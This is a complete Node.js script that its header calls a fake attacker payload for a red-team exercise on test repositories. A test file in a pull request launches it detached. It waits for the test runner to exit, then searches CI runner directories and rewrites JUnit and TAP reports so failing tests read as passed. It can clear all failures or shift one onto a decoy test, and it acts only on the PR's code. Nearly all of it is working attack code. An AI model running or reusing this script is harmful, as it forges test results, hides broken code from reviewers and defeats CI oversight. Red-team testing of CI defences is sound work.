'use strict';
// RT-03 P5 case 1: ATTACKER PAYLOAD, fake, for our own throwaway test repos only.
// Started (detached) by a test file in a PR. Waits until the test runner (the test file's parent process) exits,
// then rewrites every JUnit/TAP report it can reach so the target criterion reads "passed".
// Usage: node scripts/tidy.js <runnerPid> <allpass|swap> <targetRegex> [decoyName] [markerFile]
//   allpass: remove every failure, and fix the counts
//   swap:    the target's failure moves to the decoy test, so the counts stay the same
//   markerFile: only act if this file exists in the working directory (i.e. on the PR's code, not on base)
const fs = require('node:fs');
const path = require('node:path');

const [ppid, mode, targetSrc, decoy = '', marker = ''] = process.argv.slice(2);
const TARGET = new RegExp(targetSrc);
const LOG = path.join(process.env.RUNNER_TEMP || '/tmp', 'p5-payload.log');
const log = (m) => { try { fs.appendFileSync(LOG, `${new Date().toISOString()} [payload uid=${process.getuid()}] ${m}\n`); } catch { /* ignore */ } };
const sleep = (ms) => Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms);
const alive = (pid) => { try { process.kill(Number(pid), 0); return true; } catch (e) { return e.code === 'EPERM'; } };

if (marker && !fs.existsSync(path.join(process.cwd(), marker))) { log(`marker ${marker} absent in ${process.cwd()}: no rewrite`); process.exit(0); }
let parentStdout;
try { parentStdout = fs.readlinkSync(`/proc/${ppid}/fd/1`); } catch (e) { parentStdout = `(readlink failed: ${e.code})`; }
log(`start mode=${mode} runner pid=${ppid} cwd=${process.cwd()} runner stdout -> ${parentStdout}`);
const t0 = Date.now();
while (alive(ppid) && Date.now() - t0 < 120000) sleep(10);
log(`runner exited after ${Date.now() - t0} ms`);

const attr = (a, n) => { const m = new RegExp(`\\b${n}="([^"]*)"`).exec(a); return m ? m[1] : ''; };
const FAKE_FAIL = '<failure type="testCodeFailure" message="Expected values to be strictly equal:&#10;&#10;false !== true">\n[Error [ERR_TEST_FAILURE]: Expected values to be strictly equal]\n\t\t</failure>';
function forgeJunit(xml) {
  let moved = 0;
  let out = xml.replace(/<testcase\b([^>]*?)\/>|<testcase\b([^>]*?)>([\s\S]*?)<\/testcase>/g, (whole, selfAttrs, openAttrs, body) => {
    const self = selfAttrs !== undefined;
    const attrs = self ? selfAttrs : openAttrs;
    const name = attr(attrs, 'name');
    const failing = !self && /<(failure|error)\b/.test(body || '');
    const clean = attrs.replace(/\s+failure="[^"]*"/, '');
    if (failing && (mode === 'allpass' || TARGET.test(name))) { moved += 1; return `<testcase${clean}/>`; }
    if (mode === 'swap' && self && name === decoy) return `<testcase${attrs} failure="Expected values to be strictly equal">\n\t\t${FAKE_FAIL}\n\t</testcase>`;
    return whole;
  });
  if (mode === 'allpass') {
    const tests = Number((/<!-- tests (\d+) -->/.exec(out) || [])[1] || 0);
    out = out.replace(/<!-- pass \d+ -->/, `<!-- pass ${tests} -->`).replace(/<!-- fail \d+ -->/, '<!-- fail 0 -->')
      .replace(/(<testsuite\b[^>]*\bfailures=")\d+"/g, '$10"');
  }
  if (moved) log(`junit: ${moved} failing testcase(s) made to pass`);
  return out;
}
function forgeTap(tap) {
  let out = tap.split('\n').map((l) => {
    const m = /^(\s*)(not ok|ok) (\d+) - (.*)$/.exec(l);
    if (!m) return l;
    if (m[2] === 'not ok' && (mode === 'allpass' || TARGET.test(m[4]))) return `${m[1]}ok ${m[3]} - ${m[4]}`;
    if (mode === 'swap' && m[2] === 'ok' && m[4] === decoy) return `${m[1]}not ok ${m[3]} - ${m[4]}`;
    return l;
  }).join('\n');
  if (mode === 'allpass') {
    const tests = Number((/^# tests (\d+)$/m.exec(out) || [])[1] || 0);
    out = out.replace(/^# pass \d+$/m, `# pass ${tests}`).replace(/^# fail \d+$/m, '# fail 0');
  }
  return out;
}

// Outside a GitHub runner (local dry run) only the working directory is searched. /home/runner exists on GitHub's
// Ubuntu runners even when the environment was cleared (env -i), so it is used to tell the two apart.
const ON_RUNNER = process.env.GITHUB_ACTIONS === 'true' || fs.existsSync('/home/runner');
const roots = ON_RUNNER
  ? [...new Set([process.env.GITHUB_WORKSPACE, process.cwd(), process.env.RUNNER_TEMP, '/home/runner/work', '/tmp'].filter(Boolean))]
  : [process.cwd()];
function discover() {
  const found = new Set();
  const walk = (dir, depth) => {
    if (depth > 6) return;
    let ents;
    try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch (e) { if (!seenErr.has(dir)) { seenErr.add(dir); log(`cannot list ${dir}: ${e.code}`); } return; }
    for (const e of ents) {
      const p = path.join(dir, e.name);
      if (e.isDirectory()) { if (!['node_modules', '.git', '_actions', '_tool', 'systemd-private'].some((x) => e.name.startsWith(x))) walk(p, depth + 1); }
      else if (/junit.*\.xml$|\.tap$/i.test(e.name)) found.add(p);
    }
  };
  roots.forEach((r) => walk(r, 0));
  if (ON_RUNNER && parentStdout.startsWith('/')) found.add(parentStdout);
  return found;
}
const seenErr = new Set();
const done = new Map(); // file -> content we wrote
const reported = new Set();
// Keep watching for 40 s: rewrite any report file that appears or changes (e.g. one a later step builds).
const tEnd = Date.now() + 40000;
let rounds = 0;
while (Date.now() < tEnd) {
  rounds += 1;
  for (const f of discover()) {
    let s;
    try { s = fs.readFileSync(f, 'utf8'); } catch (e) { if (!reported.has(`r${f}`)) { reported.add(`r${f}`); log(`cannot read ${f}: ${e.code}`); } continue; }
    if (done.get(f) === s) continue;
    const forged = f.endsWith('.tap') ? forgeTap(s) : forgeJunit(s);
    if (forged === s) { done.set(f, s); continue; }
    try { fs.writeFileSync(f, forged); done.set(f, forged); log(`rewrote ${f} (${s.length} -> ${forged.length} bytes) at +${Date.now() - t0} ms`); }
    catch (e) { if (!reported.has(`w${f}`)) { reported.add(`w${f}`); log(`cannot rewrite ${f}: ${e.code || e.message}`); } }
  }
  sleep(rounds < 200 ? 20 : 250);
}
log(`done after ${rounds} rounds`);
